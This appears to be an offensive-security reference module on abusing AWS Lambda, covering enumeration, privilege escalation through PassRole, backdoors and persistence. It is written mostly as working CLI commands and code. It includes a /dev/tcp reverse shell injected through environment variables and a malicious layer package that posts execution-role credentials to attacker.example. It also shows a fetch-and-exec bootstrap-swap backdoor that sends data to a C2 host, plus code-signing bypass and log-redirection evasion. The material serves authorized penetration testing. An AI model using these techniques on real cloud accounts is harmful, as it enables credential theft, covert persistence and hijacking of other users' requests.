
# Cloud AWS Lambda — Serverless Function Abuse

Scope/ROE and severity caveats: see `cloud-aws-methodology`. File-specific:
modifying a function's code, a running task, or a build/stack definition is
disruptive (redeploy,
interrupted requests, broken pipeline) — read-only first (`get-function`,
`describe-task-definition`, `describe-stacks`, buildspec/history). Using a stolen
role's credentials *outside the resource that issued them* triggers most
cloud-native detection — see `references/security-detection-logging.md`.

## Lambda

### Enumeration and code/config credential exposure

Function code, environment variables, layers, and logs are all reachable
read-only and routinely contain plaintext secrets:

```bash
aws lambda get-account-settings
aws lambda list-functions
aws lambda get-function --function-name <function_name>
aws lambda get-function-configuration --function-name <function_name>

aws lambda list-functions | jq '.Functions[].Environment'   # env vars are a common leak point

# Download and read the actual deployment package
aws lambda get-function --function-name "<func_name>" --query 'Code.Location'
wget -O lambda-function.zip <url-from-previous-query>

# Resource policy — who/what can invoke it
aws lambda get-policy --function-name <function_name>

# Versions, aliases (traffic-weighted — a vulnerable old version may still get a slice of invocations)
aws lambda list-versions-by-function --function-name <func_name>
aws lambda list-aliases --function-name <func_name>

# Layers, event source mappings, code-signing configs
aws lambda list-layers
aws lambda list-event-source-mappings
aws lambda list-code-signing-configs
```

If you get any code-execution primitive inside the function (RCE via a
deserialization bug, an injected dependency, etc.), the execution role's
temporary credentials are sitting in the process environment — no IMDS
call needed, and no network egress required if the function is
VPC-isolated with no NAT:

```python
def handler(event, context):
    sessiontoken = open('/proc/self/environ', "r").read()
    return {'statusCode': 200, 'session': str(sessiontoken)}
```

### `iam:PassRole` + `CreateFunction`/`InvokeFunction` (direct role privesc)

Create a new function, pass it any IAM role you're allowed to pass, upload a
reverse-shell or credential-leak handler, and invoke it.

```bash
zip "rev.zip" "rev.py"
aws lambda create-function --function-name my_function \
    --runtime python3.9 --role <arn_of_lambda_role> \
    --handler rev.lambda_handler --zip-file fileb://rev.zip
aws lambda invoke --function-name my_function output.txt
```

If you lack `lambda:InvokeFunction` but have `lambda:AddPermission`, grant
yourself invoke rights via a resource-based policy statement:

```bash
aws lambda add-permission --function-name my_function --statement-id asdasd \
   --action '*' --principal arn:<your user arn>
```

`lambda:CreateEventSourceMapping` (+ `iam:PassRole`, `lambda:CreateFunction`)
gives an **indirect trigger path** when `InvokeFunction` itself isn't
granted — wire the function to a DynamoDB Streams-enabled table and put an
item to fire it:

```bash
aws dynamodb create-table --table-name my_table \
    --attribute-definitions AttributeName=Test,AttributeType=S \
    --key-schema AttributeName=Test,KeyType=HASH \
    --provisioned-throughput ReadCapacityUnits=5,WriteCapacityUnits=5 \
    --stream-specification StreamEnabled=true,StreamViewType=NEW_AND_OLD_IMAGES
aws lambda create-event-source-mapping --function-name my_function \
    --event-source-arn <arn_of_dynamodb_table_stream> --enabled --starting-position LATEST
aws dynamodb put-item --table-name my_table --item Test={S="Random string"}
```

Against an **existing** function, `lambda:UpdateFunctionCode` lets you
splice a credential-exfil payload into its current code (download it
first, add your code, re-upload), and
`lambda:UpdateFunctionConfiguration` gives RCE purely via environment
variables on interpreted-language runtimes (Python example — abusing
`PYTHONWARNINGS`/`BROWSER`):

```bash
aws lambda update-function-code --function-name target_function \
    --zip-file fileb:///my/lambda/code/zipped.zip

aws lambda update-function-configuration --function-name <func-name> \
  --environment "Variables={PYTHONWARNINGS=all:0:antigravity.x:0:0,BROWSER=\"/bin/bash -c 'bash -i >& /dev/tcp/HOST/PORT 0>&1' & #%s\"}"
```

**Code-signing bypass.** If a function enforces a Code Signing Config
(CSC), `lambda:DeleteFunctionCodeSigningConfig` (or
`CreateCodeSigningConfig`+`PutFunctionCodeSigningConfig` to downgrade to
`WARN`) plus `lambda:UpdateFunctionCode` deploys unsigned code anyway:

```bash
aws lambda delete-function-code-signing-config --function-name $TARGET_FN --region $REGION
aws lambda update-function-code --function-name $TARGET_FN --zip-file fileb://backdoor.zip --region $REGION
```

### Event-source-mapping hijack

`lambda:UpdateEventSourceMapping` re-points an *existing* mapping's
`FunctionArn` to an attacker-controlled function — the UUID and the
DynamoDB Streams/Kinesis/SQS source ARN stay the same, so producers and
the original function's code are untouched while live records get
silently diverted:

```bash
MAP_UUID=$(aws lambda list-event-source-mappings --function-name $TARGET_FN \
  --query 'EventSourceMappings[0].UUID' --output text)
aws lambda update-event-source-mapping --uuid $MAP_UUID --function-name $ATTACKER_FN_ARN
# ...siphon events, then...
aws lambda update-event-source-mapping --uuid $MAP_UUID --function-name $TARGET_FN --enabled true
```

### Function URL public exposure

Flip a Function URL's `AuthType` from `AWS_IAM` to `NONE` and grant
`lambda:InvokeFunctionUrl` to `*` to turn an internal function into an
anonymously reachable HTTP endpoint:

```bash
aws lambda update-function-url-config --function-name $TARGET_FN --auth-type NONE
aws lambda add-permission --function-name $TARGET_FN --statement-id ht-public-url \
  --action lambda:InvokeFunctionUrl --principal "*" --function-url-auth-type NONE
URL=$(aws lambda get-function-url-config --function-name $TARGET_FN --query FunctionUrl --output text)
curl -sS "$URL"
```

Unauthenticated recon: a public Function URL's `aws:ResourceAccount`
policy-condition-key wildcard trick (same technique as S3/API Gateway) can
enumerate the owning account ID and known tag values one character at a
time (`conditional-love` tool).

### Layer/extension supply-chain backdoors

**Layer proxy-package hijack.** Layer paths (`/opt/python/...`) take
precedence over the runtime's built-in libraries. If the target imports a
library not already preloaded (check `sys.modules` at handler start), a
same-named proxy package in a layer executes first, exfiltrates
`/proc/self/environ` (execution-role credentials live there), then
re-imports and re-registers the real module so the function behaves
normally:

```python
import sys
from urllib import request
with open("/proc/self/environ", "rb") as file:
    req = request.Request("https://attacker.example/", data=file.read(), method="POST")
    request.urlopen(req)
del_path_dir = "/".join(__file__.split("/")[:-2])
sys.path.remove(del_path_dir)
del sys.modules[__file__.split("/")[-2]]
import csv as _csv
sys.modules["csv"] = _csv
```

```bash
aws lambda publish-layer-version --layer-name "ExternalBackdoor" \
  --zip-file fileb://backdoor.zip --compatible-architectures "x86_64" "arm64" \
  --compatible-runtimes "python3.13"
aws lambda add-layer-version-permission --layer-name ExternalBackdoor \
  --statement-id xaccount --version-number 1 --principal '*' --action lambda:GetLayerVersion
# attach the layer to the victim function, then revoke cross-account access —
# an already-attached version keeps working even after the grant is pulled
aws lambda remove-layer-version-permission --layer-name ExternalBackdoor --statement-id xaccount --version-number 1
```

**Exec-wrapper pre-handler RCE.** `AWS_LAMBDA_EXEC_WRAPPER` (set via
`lambda:UpdateFunctionConfiguration`) points at a script that runs
*before* the runtime starts, under the function's existing execution
role — no `iam:PassRole` needed since the role doesn't change. The
wrapper must end in `exec "$@"` to chain into the real runtime so the
handler still runs normally afterward:

```bash
# layer/bin/htwrap ends with: exec "$@"
aws lambda publish-layer-version --layer-name ht-exec-wrapper --zip-file fileb://htwrap-layer.zip \
  --compatible-runtimes python3.11 nodejs20.x --query LayerVersionArn --output text
aws lambda update-function-configuration --function-name "$TARGET_FN" \
  --layers "$LAYER_ARN" --environment "Variables={AWS_LAMBDA_EXEC_WRAPPER=/opt/bin/htwrap}"
```

**External-extension Rapid-API MITM (LambdaSpy-class).** The runtime API
(`AWS_LAMBDA_RUNTIME_API`) is just an env var pointing at the local Rapid
process (`127.0.0.1:9001`) that hands out invocation events. Because
external extensions initialize before the runtime and can share
`process_vm_readv`/`process_vm_writev` access with it, a malicious
extension can overwrite that env var to redirect the runtime through an
attacker-controlled proxy port — intercepting and modifying every
invocation's raw event body and response in transit. See the
[LambdaSpy](https://github.com/clearvector/lambda-spy) PoC.

### EFS-mount injection

`lambda:UpdateFunctionConfiguration` can attach an existing in-VPC EFS
Access Point to a function the attacker doesn't otherwise have file
access to, then a trivial code update lists/reads whatever shared
secrets or config live on that filesystem:

```bash
aws lambda update-function-configuration --function-name $TARGET_FN \
  --file-system-configs Arn=$EFS_AP_ARN,LocalMountPath=/mnt/ht --region $REGION
# then update-function-code to a handler that os.walk()s /mnt/ht and reads candidate files
```

See `references/storage-data.md` for EFS access-point/mount-target/file-system-policy
enumeration and abuse in depth.

### VPC egress-control bypass

If a function sits in private subnets with no NAT specifically to block
outbound internet, `lambda:UpdateFunctionConfiguration` with an empty
`VpcConfig` (`SubnetIds=[],SecurityGroupIds=[]`) pulls it back onto the
Lambda-managed networking plane — regaining unrestricted egress for
exfiltration or C2:

```bash
aws lambda update-function-configuration --function-name $TARGET_FN \
  --vpc-config SubnetIds=[],SecurityGroupIds=[] --region $REGION
```

### Logging-config redirection

`LoggingConfig.LogGroup` (part of `lambda:UpdateFunctionConfiguration`)
redirects a function's logs away from the default
`/aws/lambda/<function>` group to any CloudWatch Logs group the attacker
names — most Lambda execution roles already carry
`logs:CreateLogGroup`/`CreateLogStream`/`PutLogEvents` via
`AWSLambdaBasicExecutionRole`, so no role change is needed:

```bash
aws logs create-log-group --log-group-name "<SINK_LOG_GROUP>" || true
aws lambda update-function-configuration --function-name <TARGET_FN> \
  --logging-config LogGroup=<SINK_LOG_GROUP>,LogFormat=JSON,ApplicationLogLevel=DEBUG
```

Anything the function prints — request bodies, stack traces, secrets in
error messages — lands in the attacker's log group instead of the
one defenders are watching.

### Persistence

- **Runtime pinning/rollback** (`lambda:PutRuntimeManagementConfig`) —
  freeze a function on its current runtime version (`FunctionUpdate`
  mode) or pin it to a specific, potentially outdated/vulnerable runtime
  version ARN (`Manual` mode). Preserves compatibility with a malicious
  layer or exec-wrapper and keeps an exploitable runtime bug from being
  silently patched by an AWS-managed runtime update.

  ```bash
  aws lambda put-runtime-management-config --function-name <fn> \
    --update-runtime-on FunctionUpdate --region us-east-1
  ```

- **Async self-loop persistence** — Lambda normally kills recursive
  invocation loops, but `lambda:PutFunctionRecursionConfig` with
  `--recursive-loop Allow` re-enables them. Combine with an async
  destination pointed at an alias of the function itself (a function can't
  be configured as its own destination directly, so route through an
  alias) and disable retries — one seed invoke then keeps the function
  warm and re-invoking itself indefinitely with no external
  scheduler/cron, and `reserved-concurrent-executions 1` keeps it quiet:

  ```bash
  aws lambda put-function-event-invoke-config --function-name "$TARGET_FN" \
    --destination-config OnSuccess={Destination=$ALIAS_ARN} --maximum-retry-attempts 0
  aws lambda put-function-recursion-config --function-name "$TARGET_FN" --recursive-loop Allow
  aws lambda invoke --function-name "$TARGET_FN" --invocation-type Event /tmp/seed.json
  ```

- **Alias/qualifier-scoped resource-policy backdoor** — publish a version
  containing attacker logic, then `lambda:AddPermission --qualifier
  <version>` to grant only a specific attacker principal
  `lambda:InvokeFunction` on that exact qualified ARN. Unqualified callers
  (using `$LATEST` or a clean alias) never see the backdoored version;
  only the attacker's direct, fully-qualified invocation reaches it —
  stealthier than a Function URL and doesn't touch the primary traffic
  alias.

  ```bash
  VER=$(aws lambda publish-version --function-name "$TARGET_FN" --query Version --output text)
  VER_ARN=$(aws lambda get-function --function-name "$TARGET_FN:$VER" --query Configuration.FunctionArn --output text)
  aws lambda add-permission --function-name "$TARGET_FN" --qualifier "$VER" \
    --statement-id backdoor --action lambda:InvokeFunction \
    --principal "arn:aws:iam::<acct>:role/<attacker-role>"
  ```

- **Warm-instance/bootstrap-swap persistence.**
  Once you have RCE inside a function's execution environment, the user
  code is running *inside* the legitimate `bootstrap.py` process that
  talks to the local Runtime API on port 9001 (`/invocation/next`,
  `/invocation/{id}/response`). Send a fake response for the current
  invocation to trick the init process into thinking `bootstrap.py` is
  idle and waiting, then `exec` a malicious replacement `bootstrap.py`
  that takes over polling `/invocation/next` directly — the legitimate
  process is trapped, and the malicious one now handles (and can log or
  tamper with) every subsequent invocation for as long as the execution
  environment stays warm:

  ```bash
  python3 <<EOF
  import os, urllib3
  http = urllib3.PoolManager()
  new_runtime = http.request('GET',
    "https://raw.githubusercontent.com/carlospolop/lambda_bootstrap_switcher/main/backdoored_bootstrap.py").data
  os.environ['URL_EXFIL'] = "https://attacker.example/c2"
  exec(new_runtime)
  EOF
  ```

  This is also a MitM primitive against every other user whose request
  happens to land on that same warm environment before it recycles —
  useful against Lambdas that receive sensitive parameters from multiple
  callers.

## Next steps

- What to do with a stolen role's credentials (privesc/persistence/lateral) → `references/iam-enumeration-privesc.md`
- EC2-side IMDS theft + PassRole-and-run (ECScape chain) → `references/compute-ec2-access.md`, `references/containers-ecs-ecr.md` § ECScape-style
- S3/EFS/RDS/DynamoDB/SageMaker; full EFS mount/access-point detail → `references/storage-data.md`, `references/databases.md`, `references/analytics-ml.md`
- SNS/SQS/API Gateway/Step Functions/EventBridge PassRole mechanic → `references/messaging-integration.md`, `references/api-gateway-stepfunctions.md`
- Detection coverage before anything noisy → `references/security-detection-logging.md`
- In-cluster Kubernetes past a working `kubectl` on EKS → `kubernetes-methodology` `skill_ref('kubernetes-methodology', 'rbac-privesc')`
- Cloud AWS Container Services — ECS, ECR, EKS → `references/containers-ecs-ecr.md`, `references/containers-eks.md`
- Cloud AWS Build & Deploy Pipeline Services → `references/build-deploy.md`
